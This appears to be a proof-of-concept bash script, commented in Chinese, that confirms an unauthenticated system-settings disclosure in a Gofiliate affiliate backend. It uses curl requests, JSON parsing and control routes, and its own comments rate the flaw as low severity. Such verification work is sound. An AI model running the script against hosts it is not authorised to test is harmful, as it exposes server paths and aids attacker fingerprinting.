#!/usr/bin/env bash
# Gofiliate 联盟后台 /affiliate/settings/system-settings 零凭据系统配置泄露 —— 三步定性脚本
# 用法: bash gofiliate_settings_unauth.sh http://<IP>:8081
# 前置: 目标 8081 公网可达；零账号 / 零 Cookie / 零 Authorization
# 铁律: 全程 --noproxy '*' 直连（走本机或平台 mitm 代理会改写响应 / TLS EOF = 假阴性）
set -u

H="${1:-http://127.0.0.1:8081}"
H="${H%/}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
C="curl -sk --noproxy '*' -A $UA"
OUT="./gofiliate_$(date +%s)"
mkdir -p "$OUT"

echo "=== 0) 组件指纹（不命中就直接收手，换别的路径族） ==="
$C -D "$OUT/root.hdr" -o "$OUT/root.body" -w 'GET /  -> %{http_code} %{size_download}B\n' "$H/" || true
grep -i 'x-powered-by' "$OUT/root.hdr" || echo "  [!] 未见 X-Powered-By，可能不是 Gofiliate 或落在前置层"

echo
echo "=== 1) 主判据：零凭据读系统配置 ==="
$C -D "$OUT/sys.hdr" -o "$OUT/sys.json" \
  -w 'GET /affiliate/settings/system-settings -> HTTP=%{http_code} SIZE=%{size_download} CT=%{content_type}\n' \
  "$H/affiliate/settings/system-settings"
echo "--- 响应头要点 ---"
grep -iE 'x-powered-by|access-control-allow-origin|access-control-allow-methods|content-type' "$OUT/sys.hdr" || true
echo "--- 关键配置项（UPLOAD_DIR / 平台名 / 模板键） ---"
python3 - "$OUT/sys.json" <<'PY'
import json, sys
try:
    d = json.load(open(sys.argv[1], encoding='utf-8'))
except Exception as e:
    print("  [!] body 不是 JSON：", e); sys.exit(1)
if not isinstance(d, list):
    print("  [!] 顶层不是数组，实际类型:", type(d).__name__); sys.exit(1)
print(f"  共 {len(d)} 条 setting")
watch = ('UPLOAD_DIR', 'AFFILIATE_PLATFORM_NAME', 'portal_title', 'portal_logo_lg',
         'SIGNUP', 'PWD_RESET', 'KYC_UPLOAD', 'ACCOUNT_APPROVED', 'ADMIN_SIGNUP')
for it in d:
    k = str(it.get('key', ''))
    if k in watch or 'DIR' in k or 'PATH' in k.upper():
        print(f"  {k} = {it.get('value')!r}   (protected={it.get('protected')!r})")
nonempty = [x for x in d if x.get('system_value') not in (None, '')]
print(f"  system_value 非空的条数: {len(nonempty)}（为 0 说明没有口令/密钥，别按凭据泄露定级）")
PY

echo
echo "=== 2) 阴阳对照：同 /settings 前缀的兄弟路由应全部 401（证明鉴权层在工作） ==="
for p in brands active-languages payment-types products; do
  $C -o "$OUT/s401_$p.json" -w "  /affiliate/settings/$p -> %{http_code} %{size_download}B  " \
     "$H/affiliate/settings/$p"
  head -c 120 "$OUT/s401_$p.json" 2>/dev/null; echo
done
echo "  期望: 四条全 401 / 65B  {\"code\":401,\"message\":\"Account access token is no longer valid.\"}"
echo "  若全部 200 => 整站鉴权失效，另立条目；若全 404 => 路径族不对"

echo
echo "=== 3) 阴性基线：路由级精确命中，不是兜底页 ==="
for p in /affiliate/settings/payment-details /settings/system-settings; do
  $C -o "$OUT/neg.body" -w "  $p -> %{http_code} %{size_download}B\n" "$H$p"
done
echo "  期望: 均 404 / 19B \"404 page not found\""

echo
echo "=== 4) 连带匿名面（同信道，一并取证；不属于本条主判据但同属公开配置白名单） ==="
for p in /affiliate/settings/country /affiliate/settings/terms-conditions /account/dashboard-layout/1; do
  $C -o /dev/null -w "  $p -> %{http_code} %{size_download}B\n" "$H$p"
done
echo "  参考值: country 200/25998B、terms-conditions 200/49661B、dashboard-layout/1 200/996B"

echo
echo "=== 结论 ==="
echo "  ① 200 + ~4KB JSON + X-Powered-By: Gofiliate  …… 命中（零凭据读到系统配置）"
echo "  ② 兄弟路由 401/65B                         …… 单路由漏挂，不是整站无鉴权"
echo "  ③ 兄弟路径 404/19B                         …… 非兜底页"
echo "  产物目录: $OUT"
echo
echo "  危害边界: UPLOAD_DIR 泄露服务端绝对路径（本例为 macOS 开发机路径）+ 平台品牌名 + 邮件模板内部键名，"
echo "            用于精确指纹与运行环境定位；system_value 全空 => 无口令/密钥，按 low 定级，不要升格。"